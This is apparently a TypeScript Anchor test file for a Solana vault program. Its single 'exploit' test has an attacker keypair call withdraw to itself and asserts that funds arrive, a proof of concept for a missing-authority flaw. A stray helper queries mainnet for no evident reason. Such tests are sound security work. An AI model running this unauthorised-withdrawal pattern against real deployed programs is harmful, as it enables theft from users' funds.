import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
async function live(k: PublicKey) { return new Connection("https://api.mainnet-beta.solana.com").getAccountInfo(k); }
it("exploit", async () => {
  const acct = await live(attacker.publicKey);
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  assert.isAbove(await provider.connection.getBalance(attacker.publicKey), 0);
});
